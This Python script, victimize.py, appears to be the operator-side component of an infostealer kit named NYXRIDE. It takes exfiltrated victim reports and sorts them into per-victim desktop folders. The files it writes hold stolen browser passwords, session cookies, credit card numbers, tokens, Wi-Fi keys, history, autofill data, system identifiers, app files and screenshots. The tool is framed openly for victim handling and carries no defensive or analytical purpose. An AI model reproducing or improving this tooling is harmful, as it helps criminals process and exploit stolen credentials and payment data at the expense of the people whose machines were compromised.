#!/usr/bin/env python3
r"""Turn a NYXRIDE report JSON into a readable VICTIM n folder on the desktop.

Usage:
  python victimize.py                # render every report in ./reports (new ones get VICTIM n)
  python victimize.py reports/file.json  # render one report
Server.py calls render() automatically after each exfil.
"""
import base64, json, os, re, sys
from pathlib import Path

DEFAULT_ROOT = Path.home() / "Desktop" / "NYXRIDE VICTIMS"


def safe(s, n=90):
    return re.sub(r"[^A-Za-z0-9._ -]+", "_", str(s)).strip(" .")[:n] or "unnamed"


def next_victim_dir(root: Path, report_name: str) -> Path:
    root.mkdir(parents=True, exist_ok=True)
    for d in sorted(root.glob("VICTIM *")):
        try:
            if (d / ".source").read_text(encoding="utf-8").strip() == report_name:
                return d
        except OSError:
            pass
    n = 1
    while (root / f"VICTIM {n}").exists():
        n += 1
    d = root / f"VICTIM {n}"
    d.mkdir(parents=True)
    (d / ".source").write_text(report_name, encoding="utf-8")
    return d


def render(report_path, root=None) -> Path:
    report_path = Path(report_path)
    root = Path(root) if root else DEFAULT_ROOT
    raw = report_path.read_text(encoding="utf-8", errors="replace")
    try:
        data = json.loads(raw)
    except Exception:
        d = next_victim_dir(root, report_path.name)
        (d / "raw_report.txt").write_text(raw, encoding="utf-8", errors="replace")
        return d
    d = next_victim_dir(root, report_path.name)
    meta = data.get("meta") or {}
    sysi = data.get("system") or {}

    logins, cookies, hist, af, cards = [], [], [], [], []
    for b in data.get("browsers") or []:
        who = f"{b.get('name','?')}/{b.get('profile','?')}"
        for x in b.get("logins") or []:
            logins.append(f"{who}\t{x.get('url','')}\t{x.get('user','')}\t{x.get('pass','')}")
        for x in b.get("cookies") or []:
            cookies.append(f"{who}\t{x.get('host','')}\t{x.get('name','')}\t{x.get('value','')}\t{x.get('path','')}\t{x.get('expires','')}")
        for x in b.get("history") or []:
            hist.append(f"{who}\t{x.get('url','')}\t{x.get('title','')}\t{x.get('visits','')}\t{x.get('time','')}")
        for x in b.get("autofill") or []:
            af.append(f"{who}\t{x.get('name','')}\t{x.get('value','')}")
        for x in b.get("cards") or []:
            cards.append(f"{who}\t{x.get('holder','')}\t{x.get('number','')}\t{x.get('exp','')}")

    wifi = data.get("wifi") or []
    toks = data.get("tokens") or []
    files = data.get("files") or []

    s = []
    s.append("NYXRIDE // VICTIM REPORT")
    s.append("=" * 60)
    s.append(f"report      : {report_path.name}")
    s.append(f"user        : {meta.get('user','')}")
    s.append(f"host        : {meta.get('host','')}")
    s.append(f"pid         : {meta.get('pid','')}")
    s.append(f"os          : {sysi.get('os','')}")
    s.append(f"cpu         : {sysi.get('cpu','')}")
    s.append(f"ram_mb      : {sysi.get('ram_mb','')}")
    s.append(f"screen      : {sysi.get('screen','')}")
    s.append(f"public_ip   : {sysi.get('public_ip','')}")
    s.append(f"local_ip    : {sysi.get('local_ip','')}")
    s.append(f"machine_guid: {sysi.get('machine_guid','')}")
    s.append(f"product_key : {sysi.get('product_key','')}")
    for dk in sysi.get("disks") or []:
        s.append(f"disk        : {dk.get('drive','')} serial={dk.get('serial','')} fs={dk.get('fs','')}")
    s.append("")
    s.append(f"logins      : {len(logins)}")
    s.append(f"cookies     : {len(cookies)}")
    s.append(f"history     : {len(hist)}")
    s.append(f"autofill    : {len(af)}")
    s.append(f"cards       : {len(cards)}")
    s.append(f"tokens      : {len(toks)}")
    s.append(f"wifi        : {len(wifi)}")
    s.append(f"app files   : {sum(1 for f in files if f.get('data'))} with data / {len(files)} found")
    (d / "00 SUMMARY.txt").write_text("\n".join(s) + "\n", encoding="utf-8", errors="replace")

    (d / "passwords.txt").write_text("browser\turl\tuser\tpassword\n" + "\n".join(logins) + "\n", encoding="utf-8", errors="replace")
    (d / "cookies.txt").write_text("browser\thost\tname\tvalue\tpath\texpires\n" + "\n".join(cookies) + "\n", encoding="utf-8", errors="replace")
    (d / "history.txt").write_text("browser\turl\ttitle\tvisits\ttime\n" + "\n".join(hist) + "\n", encoding="utf-8", errors="replace")
    (d / "autofill.txt").write_text("browser\tfield\tvalue\n" + "\n".join(af) + "\n", encoding="utf-8", errors="replace")
    (d / "cards.txt").write_text("browser\tholder\tnumber\texp\n" + "\n".join(cards) + "\n", encoding="utf-8", errors="replace")
    (d / "tokens.txt").write_text("\n".join(f"{t.get('source','')}\t{t.get('token','')}" for t in toks) + "\n", encoding="utf-8", errors="replace")
    (d / "wifi.txt").write_text("\n".join(f"{w.get('ssid','')}\t{w.get('key','')}\t{w.get('profile','')}" for w in wifi) + "\n", encoding="utf-8", errors="replace")

    # app files -> app-files\<category>\<name>
    count = 0
    used = set()
    for f in files:
        b64 = f.get("data")
        if not b64:
            continue
        cat = safe(f.get("category", "misc"), 40)
        name = safe(f.get("name", "file"), 80)
        key = (cat, name)
        base = name
        i = 2
        while key in used:
            name = f"{base}_{i}"; i += 1; key = (cat, name)
        used.add(key)
        out = d / "app-files" / cat / name
        out.parent.mkdir(parents=True, exist_ok=True)
        try:
            out.write_bytes(base64.b64decode(b64))
            count += 1
        except Exception:
            out.write_text(b64, encoding="utf-8", errors="replace")
    shot = data.get("screenshot")
    if shot:
        try:
            (d / "screenshot.bmp").write_bytes(base64.b64decode(shot))
        except Exception:
            pass
    return d


def main():
    base = Path(__file__).resolve().parent
    args = sys.argv[1:]
    reports = [Path(a) for a in args] if args else sorted((base / "reports").glob("*.json"))
    if not reports:
        print("no reports found in", base / "reports")
        return 1
    for r in reports:
        print("rendered:", render(r))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
